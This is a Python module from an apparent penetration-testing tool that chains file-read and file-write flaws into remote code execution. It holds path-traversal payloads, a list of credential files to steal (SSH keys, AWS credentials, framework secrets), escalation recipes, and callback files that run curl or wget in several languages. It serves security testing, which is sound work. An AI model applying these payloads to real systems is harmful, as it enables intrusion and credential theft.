#------------------------------------------------------------------------------
# Wyrm — wyrm/security/filechain.py
# Part of Wyrm, the privacy & security browser by ByKh R&D Group (https://bykh.org)
# Copyright (c) 2023-present ByKh R&D Group. Licensed under the MIT License (see LICENSE).
# Authors: Kim, Oda, Kwan, Naly
#------------------------------------------------------------------------------
"""File read / write → RCE chaining (proof-of-impact).

A path-traversal / LFI read or an arbitrary file write is a finding on its own, but what a report needs is the
*chain* to code execution. This module is the escalation layer on top of the read/write primitive:

  * READ → RCE: a curated set of high-value files that, if the read primitive can reach them, each unlock a
    concrete RCE path (an SSH key to log in with, a framework secret to forge a session / trigger a
    deserialization gadget, cloud credentials to pivot, container env secrets). Wyrm reads them through the
    existing traversal payloads (:mod:`wyrm.security.exploit`) and, for each one that leaks, reports the exact
    escalation lead — never guessing from a status code, always a content signature.

  * WRITE → RCE: a minimal, BENIGN proof file whose only action is a single callback to Wyrm's OOB listener.
    Dropped by an arbitrary-write / upload primitive into a script-executed directory, a callback confirms code
    execution without the file being a working webshell (it runs no attacker command, reads/writes nothing).

Pure and unit-tested. It builds candidates and classifies responses; it never fetches, writes or executes.
"""
from __future__ import annotations

import base64

from . import exploit

# Files that turn an arbitrary READ into a concrete RCE lead. Each: a path (no leading slash — the traversal
# payload adds the climb), the content signature that *proves* the read, and the escalation it unlocks.
RCE_READ_TARGETS = [
    {"key": "ssh_key", "path": "root/.ssh/id_rsa", "platform": "unix", "sig": "PRIVATE KEY",
     "lead": "Private SSH key → log in over SSH as that user for a direct shell."},
    {"key": "environ", "path": "proc/self/environ", "platform": "unix", "sig": "PATH=",
     "lead": "Process environment → leaked DB / cloud / API secrets; a framework SECRET_KEY here enables "
             "signed-cookie or deserialization RCE."},
    {"key": "aws_creds", "path": "root/.aws/credentials", "platform": "unix", "sig": "aws_secret_access_key",
     "lead": "AWS access keys → cloud API access; pivot via SSM / Run-Command to RCE on instances."},
    {"key": "laravel_env", "path": ".env", "platform": "app", "sig": "APP_KEY",
     "lead": "Laravel APP_KEY → forge/decrypt the session cookie; the encrypted-cookie deserialization gives RCE."},
    {"key": "django_settings", "path": "app/settings.py", "platform": "app", "sig": "SECRET_KEY",
     "lead": "Django SECRET_KEY → forge signed sessions; with the pickle session backend, RCE."},
    {"key": "flask_config", "path": "app/config.py", "platform": "app", "sig": "SECRET_KEY",
     "lead": "Flask SECRET_KEY → forge the session cookie; server-side pickle sessions give RCE."},
    {"key": "rails_secret", "path": "config/secrets.yml", "platform": "app", "sig": "secret_key_base",
     "lead": "Rails secret_key_base → forge the signed session → Marshal deserialization RCE."},
    {"key": "wp_config", "path": "var/www/html/wp-config.php", "platform": "app", "sig": "DB_PASSWORD",
     "lead": "WordPress DB creds + auth salts → DB/admin access → plugin/theme-editor RCE."},
    {"key": "tomcat_users", "path": "opt/tomcat/conf/tomcat-users.xml", "platform": "app", "sig": "manager",
     "lead": "Tomcat manager credentials → deploy a WAR via the manager app → RCE."},
]

# Benign WRITE → RCE proof files: each does nothing but fetch the OOB URL once. {url} is substituted.
WRITE_PROOFS = {
    "php":     (".php", "<?php echo @file_get_contents('{url}'); ?>"),
    "jsp":     (".jsp", "<% new java.net.URL(\"{url}\").openStream().close(); %>"),
    "aspx":    (".aspx", "<%@ Page Language=\"C#\" %><% new System.Net.WebClient().DownloadString(\"{url}\"); %>"),
    "python":  (".py", "import urllib.request; urllib.request.urlopen('{url}').read()"),
    "shell":   (".sh", "curl -s {url} || wget -qO- {url}"),
}


# The traversal encodings servers vary on, as callables (depth, path) -> one candidate. Phase 1 finds which one
# reads /etc/passwd; phase 2 reuses that exact style+depth for every RCE target, so the chain is a handful of
# requests, not a full cross-product.
TRAVERSAL_STYLES = {
    "unix": lambda d, f: "../" * d + f,
    "win":  lambda d, f: "..\\" * d + f.replace("/", "\\"),
    "url":  lambda d, f: "..%2f" * d + f,
    "dots": lambda d, f: "....//" * d + f,
}

#: /etc/passwd leaks exactly when both appear — a real read, not a soft-404 echo.
PASSWD_SIG = ("root:", ":0:0:")


def build_candidate(style: str, depth: int, path: str) -> str:
    """One traversal candidate for `path` in the named `style` at `depth` climbs (see TRAVERSAL_STYLES)."""
    return TRAVERSAL_STYLES.get(style, TRAVERSAL_STYLES["unix"])(depth, path)


def reads_passwd(text: str) -> bool:
    """True when a response is a genuine ``/etc/passwd`` read (both signatures present)."""
    return bool(text) and all(s in text for s in PASSWD_SIG)


def _dedup(items):
    seen, out = set(), []
    for i in items:
        if i not in seen:
            seen.add(i)
            out.append(i)
    return out


def read_candidates(path: str, depth: int = 8) -> list[str]:
    """Every way to point a file-read sink at `path`: the traversal encodings (reused from exploit), an absolute
    path, the ``file://`` wrapper, and — for a ``.php`` source — the ``php://filter`` base64 wrapper that reads
    source without executing it. Read-only candidates; nothing is fetched here."""
    cands = list(exploit.traversal_payloads(path, depth))
    cands.append("/" + path)
    cands.append("file:///" + path)
    if path.endswith(".php"):
        cands.append(f"php://filter/convert.base64-encode/resource=/{path}")
    return _dedup(cands)


def read_confirmed(text: str, target: dict) -> bool:
    """A read is proven when the target's content signature appears in the response — directly, or after
    base64-decoding it (the ``php://filter`` wrapper returns base64). Never a guess from status alone."""
    sig = target.get("sig")
    if not text or not sig:
        return bool(text) and not sig  # signatureless target: any content is 'read' (weakly)
    if exploit.lfi_confirmed(text, sig):
        return True
    try:                                   # php://filter source comes back base64-encoded
        dec = base64.b64decode(text.strip(), validate=False).decode("latin-1", "ignore")
    except Exception:  # noqa: BLE001
        dec = ""
    return bool(dec) and sig in dec


def rce_leads(leaked_keys) -> list[str]:
    """The escalation lead for each RCE-enabling file that leaked, in the curated order."""
    keys = set(leaked_keys)
    return [t["lead"] for t in RCE_READ_TARGETS if t["key"] in keys]


def write_proof(lang: str, oob_url: str, marker: str = "wyrm") -> dict:
    """A benign write→RCE proof file for `lang` whose only action is a callback to `oob_url`. Returns
    ``{"filename", "content", "ext", "note"}``. It is deliberately not a usable webshell — it runs no
    attacker-supplied command and touches no files; a callback alone proves the directory executes code."""
    ext, tmpl = WRITE_PROOFS.get(lang, WRITE_PROOFS["php"])
    url = (oob_url or "").replace("'", "").replace('"', "").strip()
    return {"filename": f"{marker}_proof{ext}", "ext": ext, "content": tmpl.format(url=url),
            "note": "Upload this where the server executes it (web root / upload dir). A callback confirms code "
                    "execution; the file runs no command and changes nothing."}


def verdict(oob_hit: bool) -> dict:
    """Confirmed only when Wyrm's OOB listener saw the callback from the written file."""
    return {"confirmed": bool(oob_hit),
            "detail": ("Callback received — the written file executed: remote code execution confirmed." if oob_hit
                       else "No callback yet. The upload directory may not execute that language, the file may be "
                            "stored out of the web root, or the server can't reach your OOB listener.")}
